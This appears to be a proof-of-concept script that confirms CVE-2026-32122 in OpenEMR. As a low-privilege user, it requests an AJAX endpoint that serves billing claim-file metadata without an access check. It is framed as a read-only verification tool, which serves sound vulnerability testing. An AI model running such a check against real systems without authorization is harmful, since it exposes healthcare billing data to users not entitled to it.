#!/usr/bin/env python3
"""
CVE-2026-32122 - OpenEMR < 8.0.0.1 Claim File Tracker AJAX missing authorization
(read/confirm only)

The Claim File Tracker UI (interface/billing/billing_tracker.php) enforces the
acct/eob|bill ACL, but its data backend library/ajax/billing_tracker_ajax.php enforces
ONLY a CSRF token - no ACL. Any authenticated user (no billing permission) can read billing
claim-file metadata (partners, filenames, claim IDs, transmission status).

Tested as the LOW-PRIV user. Confirm (read-only, differential): the UI page is ACL-denied
to low-priv, while the AJAX endpoint returns a valid JSON {"data": ...} response (HTTP 200,
no ACL denial) - proving the missing function-level access control.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

UI = "/interface/billing/billing_tracker.php"
AJAX = "/library/ajax/billing_tracker_ajax.php"
DENY = ("not authori", "access denied", "acl")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2
    tok = get_csrf(sess, base, args.site)
    if not tok:
        print("[-] Could not obtain CSRF token.")
        return 2
    try:
        ui = sess.get(base + UI, params={"site": args.site}, timeout=20, verify=False).text
        aj = sess.get(base + AJAX, params={"site": args.site, "csrf_token_form": tok},
                      timeout=20, verify=False).text
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    ui_denied = any(m in ui.lower() for m in DENY)
    ajax_served = aj.strip().startswith('{"data"') and "csrfNotVerified" not in aj \
        and not any(m in aj.lower() for m in DENY)

    if ui_denied and ajax_served:
        print("[+] CVE-2026-32122 CONFIRMED - billing_tracker_ajax.php serves claim data with no ACL.")
        print("[+] Low-priv '%s': UI page ACL-denied, but AJAX backend returned: %s"
              % (args.user, aj[:120]))
        return 0
    print("[-] Not confirmed: ui_denied=%s ajax_served=%s ajax_head=%r"
          % (ui_denied, ajax_served, aj[:120]))
    return 2


if __name__ == "__main__":
    sys.exit(main())
